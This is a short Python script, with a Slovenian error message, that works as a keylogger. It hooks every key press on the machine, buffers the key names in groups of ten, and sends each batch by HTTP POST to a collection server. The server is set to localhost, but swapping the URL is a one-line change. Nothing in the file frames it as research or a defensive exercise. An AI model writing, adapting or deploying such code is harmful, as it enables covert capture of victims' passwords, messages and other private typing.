import keyboard
import requests
import threading

BUFFER_SIZE = 10
SERVER_URL = "http://localhost:5000/data"

buffer = []


def send_request(url, keys):
    try:
        requests.post(url, json={"keys": keys}, timeout=3)
    except Exception as e:
        print("Napaka pri pošiljanju:", e)


def on_key_press(event):
    global buffer
    buffer.append(event.name)

    if len(buffer) >= BUFFER_SIZE:
        keys_to_send = buffer.copy()
        buffer.clear()

        thread = threading.Thread(
            target=send_request,
            args=(SERVER_URL, keys_to_send)
        )
        thread.start()


keyboard.on_press(on_key_press)
keyboard.wait("esc")